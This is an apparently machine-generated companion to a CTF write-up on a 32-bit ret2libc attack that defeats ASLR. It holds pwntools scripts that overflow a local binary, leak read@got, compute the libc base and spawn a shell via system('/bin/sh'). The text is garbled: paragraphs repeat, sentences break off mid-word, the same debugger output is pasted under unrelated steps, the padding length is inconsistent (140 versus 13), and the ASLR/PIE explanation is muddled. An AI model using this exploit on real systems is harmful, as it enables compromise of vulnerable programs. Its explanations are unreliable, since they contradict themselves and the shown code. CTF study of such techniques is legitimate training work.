# Ret2libc ( return to libc attack )

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-888581D8F619A183`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/BufferOverflows/ret2libc/32bit/ret2libc-aslr.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/ret2libc/32bit/ret2libc-aslr.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

ASLR, short for Address Space Layout Randomization is a security mitigaion technique which randomizes the address of functions which makes it harder for exploiting binaries via ret2libc technique. This security mitigation can be defeated by leaking an address from GOT section and calculating the base address by subtracting the leaked address from the exact offset of the function. Now, the functions in Dynamic Libraries are stored at certain address offsets, that is becasue PIE is enabled which stands for Position Independent Executable, this randmoizes the vase address of the binary and store the functions at specific offsets which calculated at runtime. In order to defeat the ASLR, we need

## Concept

ASLR, short for Address Space Layout Randomization is a security mitigaion technique which randomizes the address of functions which makes it harder for exploiting binaries via ret2libc technique. This security mitigation can be defeated by leaking an address from GOT section and calculating the base address by subtracting the leaked address from the exact offset of the function. Now, the functions in Dynamic Libraries are stored at certain address offsets, that is becasue PIE is enabled which stands for Position Independent Executable, this randmoizes the vase address of the binary and store the functions at specific offsets which calculated at runtime. In order to defeat the ASLR, we need

## Objective

Reproduce the documented solution for Ret2libc ( return to libc attack ) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- About `ASLR
- About `ASLR` (command 2)
- Finding offset to EIP
- Finding offset to EIP (command 2)

## Tools

python, pwntools, gdb, file, radare2

## Phases

### analysis: About `ASLR`

ASLR, short for Address Space Layout Randomization is a security mitigaion technique which randomizes the address of functions which makes it harder for exploiting binaries via ret2libc technique. This security mitigation can be defeated by leaking an address from GOT section and calculating the base address by subtracting the leaked address from the exact offset of the function. Now, the functions in Dynamic Libraries are stored at certain address offsets, that is becasue PIE is enabled which s

Documented artifact:
----------------------------------------------------------------------------------------
|  padding to EIP | function | function to print the address | gadets | args1.....argsN|
----------------------------------------------------------------------------------------

### analysis: About `ASLR` (command 2)

ASLR, short for Address Space Layout Randomization is a security mitigaion technique which randomizes the address of functions which makes it harder for exploiting binaries via ret2libc technique. This security mitigation can be defeated by leaking an address from GOT section and calculating the base address by subtracting the leaked address from the exact offset of the function. Now, the functions in Dynamic Libraries are stored at certain address offsets, that is becasue PIE is enabled which s

Documented artifact:
----------------------------------------
| padding to EIP | puts@plt | puts@got |
----------------------------------------

### analysis: Finding offset to EIP

We are going to use gef's patter create to create a cyclic pattern and then find the exact offset to EIP which will save us the time of finding offset by trial and error. So, the offset to EIP is 13, now let's do a dummy check by sending b"A"*13 + p32(0xdeadbeef) and see the EIP. Let's run it and then attach it to gdb. Attaching it t gdb:- Then continuing the exploit script, in gdb we can see:-

```python
from pwn import *

p = process("./chall")
elf = ELF("chall")
libc = elf.libc
gadget = 0x080484e9 #  pop esi; pop edi; pop ebp; ret;
payload = b"A"*13
pause()    # Pause the process to attach it to GDB
p.sendline(payload)
p.interactive()
```

**Expected:** gef➤  pattern create 100
[+] Generating a pattern of 100 bytes
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
[+] Saved as '$_gef1'
gef➤  r
Starting program: /home/d4mianwayne/Pwning/rop/chall 
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa

Program received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

[!] Cannot disassemble from $PC
[!] Cannot access memory at address 0x65616161
───────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "chall", stopped 0x65616161 in ?? (), reason: SIGSEGV
─────────────────────────────────────────────────────────────────────────────────────────────── trace ────
──────────────────────────────────────────────────────────────────────────────────────────────────────────
0x65616161 in ?? ()
gef➤  pattern search 0x65616161
...
d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 7162
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO

### analysis: Finding offset to EIP (command 2)

We are going to use gef's patter create to create a cyclic pattern and then find the exact offset to EIP which will save us the time of finding offset by trial and error. So, the offset to EIP is 13, now let's do a dummy check by sending b"A"*13 + p32(0xdeadbeef) and see the EIP. Let's run it and then attach it to gdb. Attaching it t gdb:- Then continuing the exploit script, in gdb we can see:-

Documented artifact:
gef➤  attach 7162
Attaching to program: /home/d4mianwayne/Pwning/rop/chall, process 7162
Reading symbols from /lib/i386-linux-gnu/libc.so.6...Reading symbols from /usr/lib/debug//lib/i386-linux-gnu/libc-2.27.so...done.
done.

-- snip 

gef➤  c
Continuing.

**Expected:** gef➤  pattern create 100
[+] Generating a pattern of 100 bytes
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
[+] Saved as '$_gef1'
gef➤  r
Starting program: /home/d4mianwayne/Pwning/rop/chall 
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa

Program received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

[!] Cannot disassemble from $PC
[!] Cannot access memory at address 0x65616161
───────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "chall", stopped 0x65616161 in ?? (), reason: SIGSEGV
─────────────────────────────────────────────────────────────────────────────────────────────── trace ────
──────────────────────────────────────────────────────────────────────────────────────────────────────────
0x65616161 in ?? ()
gef➤  pattern search 0x65616161
...
d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 7162
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO

### analysis: Finding offset to EIP (command 3)

We are going to use gef's patter create to create a cyclic pattern and then find the exact offset to EIP which will save us the time of finding offset by trial and error. So, the offset to EIP is 13, now let's do a dummy check by sending b"A"*13 + p32(0xdeadbeef) and see the EIP. Let's run it and then attach it to gdb. Attaching it t gdb:- Then continuing the exploit script, in gdb we can see:-

Documented artifact:
──────────────────────────────────────────────────────────────────────────────────────────────────────────
0xdeadbeef in ?? ()

**Expected:** gef➤  pattern create 100
[+] Generating a pattern of 100 bytes
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
[+] Saved as '$_gef1'
gef➤  r
Starting program: /home/d4mianwayne/Pwning/rop/chall 
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa

Program received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

[!] Cannot disassemble from $PC
[!] Cannot access memory at address 0x65616161
───────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "chall", stopped 0x65616161 in ?? (), reason: SIGSEGV
─────────────────────────────────────────────────────────────────────────────────────────────── trace ────
──────────────────────────────────────────────────────────────────────────────────────────────────────────
0x65616161 in ?? ()
gef➤  pattern search 0x65616161
...
d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 7162
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO

### analysis: Leaking `GOT` Address

Since there is no puts, we have to use write to leak a GOT address. since this binary has write, write it takes 3 arguments, giving it into the ROP chain would segfault so we need a gadget in order to push those arguments to stack and eventually, they'll get passed to the write function. 0x1: To print the leak at the stdout. GOT Address : The GOT address to print. Now, let's create the ROP chain which will be used to leak the address: Where gadget would be pop esi; pop edi; pop ebp; ret; stored

Documented artifact:
-------------------------------------------------------------------------------------------------------
|  padding to EIP | write@plt | pop esi; pop edi; pop ebp; ret;  | 0x1 | GOT Address | bytes to write |
-------------------------------------------------------------------------------------------------------

**Expected:** d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 8064
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[*] '/lib/i386-linux-gnu/libc-2.27.so'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Paused (press any to continue)
...
gef➤  c
Continuing.

Thread 1 "chall" received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

gef➤  p read
$3 = {ssize_t (int, void *, size_t)} 0xf7e6fcb0 
...
PIE:      PIE enabled
[*] Paused (press any to continue)
[*] read@libc: 0xf7e6fcb0
[*] Switching to interactive mode
...
d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 8139
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[*] '/lib/i386-linux-gnu/libc-2.27.so'
    Arch:     i38

### analysis: Leaking `GOT` Address (command 2)

Since there is no puts, we have to use write to leak a GOT address. since this binary has write, write it takes 3 arguments, giving it into the ROP chain would segfault so we need a gadget in order to push those arguments to stack and eventually, they'll get passed to the write function. 0x1: To print the leak at the stdout. GOT Address : The GOT address to print. Now, let's create the ROP chain which will be used to leak the address: Where gadget would be pop esi; pop edi; pop ebp; ret; stored

```python
payload += p32(elf.plt['write'])
payload += p32(gadget)
payload += p32(1)
payload += p32(elf.got['read'])
payload += p32(0x8)
```

**Expected:** d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 8064
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[*] '/lib/i386-linux-gnu/libc-2.27.so'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Paused (press any to continue)
...
gef➤  c
Continuing.

Thread 1 "chall" received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

gef➤  p read
$3 = {ssize_t (int, void *, size_t)} 0xf7e6fcb0 
...
PIE:      PIE enabled
[*] Paused (press any to continue)
[*] read@libc: 0xf7e6fcb0
[*] Switching to interactive mode
...
d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 8139
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[*] '/lib/i386-linux-gnu/libc-2.27.so'
    Arch:     i38

### analysis: Leaking `GOT` Address (command 3)

Since there is no puts, we have to use write to leak a GOT address. since this binary has write, write it takes 3 arguments, giving it into the ROP chain would segfault so we need a gadget in order to push those arguments to stack and eventually, they'll get passed to the write function. 0x1: To print the leak at the stdout. GOT Address : The GOT address to print. Now, let's create the ROP chain which will be used to leak the address: Where gadget would be pop esi; pop edi; pop ebp; ret; stored

```python
from pwn import *

p = process("./chall")

elf = ELF("chall")
libc = elf.libc

gadget = 0x080484e9 #  pop esi; pop edi; pop ebp; ret;

payload = b"A"*13 # Offset to `EIP`
payload += p32(elf.plt['write']) # Calling `write`
payload += p32(gadget) # Passing Gadgets
payload += p32(1) # Giving 1st argument
payload += p32(elf.got['read']) # Giving 2nd argument
payload += p32(0x8) # Giving 3rd argument
pause()    # Pause the process to attach it to GDB

p.sendline(payload) # Sending payload

read_leaked = u32(p.recv()[:4].strip().ljust(4, b"\x00")) # Recieving the 4 bytes and making it aligned
log.info("read@libc: "+hex(read_leaked)) # Logging

p.interactive()
```

**Expected:** d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 8064
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[*] '/lib/i386-linux-gnu/libc-2.27.so'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] Paused (press any to continue)
...
gef➤  c
Continuing.

Thread 1 "chall" received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

gef➤  p read
$3 = {ssize_t (int, void *, size_t)} 0xf7e6fcb0 
...
PIE:      PIE enabled
[*] Paused (press any to continue)
[*] read@libc: 0xf7e6fcb0
[*] Switching to interactive mode
...
d4mianwayne@oracle:~/Pwning/rop$ python3 chall.py 
[+] Starting local process './chall': pid 8139
[*] '/home/d4mianwayne/Pwning/rop/chall'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x8048000)
[*] '/lib/i386-linux-gnu/libc-2.27.so'
    Arch:     i38

### exploitation: Spawning Shell

Now, we have the libc base address, all we need to do is calculate the address of system. Second payload would be:- Now, our exploit look like:- We are done.

Documented artifact:
------------------------------------------------------
| "A"*140 | system_addr + dummy_ret + /bin/sh address|
------------------------------------------------------

### exploitation: Spawning Shell (command 2)

Now, we have the libc base address, all we need to do is calculate the address of system. Second payload would be:- Now, our exploit look like:- We are done.

```python
from pwn import *

p = process("./chall")
elf = ELF("chall")
libc = elf.libc
gadget = 0x080484e9 #  pop esi; pop edi; pop ebp; ret;

'''
ROP Chain 1st

Doing `write(1, read@got, 0x8)`
'''
payload = b"A"*13
payload += p32(elf.plt['write'])
payload += p32(gadget)
payload += p32(1)
payload += p32(elf.got['read'])
payload += p32(0x8)
'''
Calling `main` again to send 2nd chain
'''

payload += p32(elf.symbols['main']) # `main` address
#pause() 
p.sendline(payload) # Sending 1st payload

'''
Parsing the leaked address
'''

read_leaked = u32(p.recv()[:4].strip().ljust(4, b"\x00"))
log.info("read@libc: "+hex(read_leaked))

'''
Updating the libc address
'''

libc.address = read_leaked - libc.symbols['read']

'''
Calclating the address for `system` and `/bin/sh`
'''
system = libc.symbols['system']
bin_sh = next(libc.search(b"/bin/sh\x00"))
'''
ROP Chain 2nd
Calling `system("/bin/sh\x00")
'''

payload = b"A"*13
payload += p32(system)
payload += p32(0xdeadbeef)
payload += p32(bin_sh)

p.sendline(payload) # Sending the second payload
p.interactive()
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/BufferOverflows/ret2libc/32bit/ret2libc-aslr.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/ret2libc/32bit/ret2libc-aslr.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
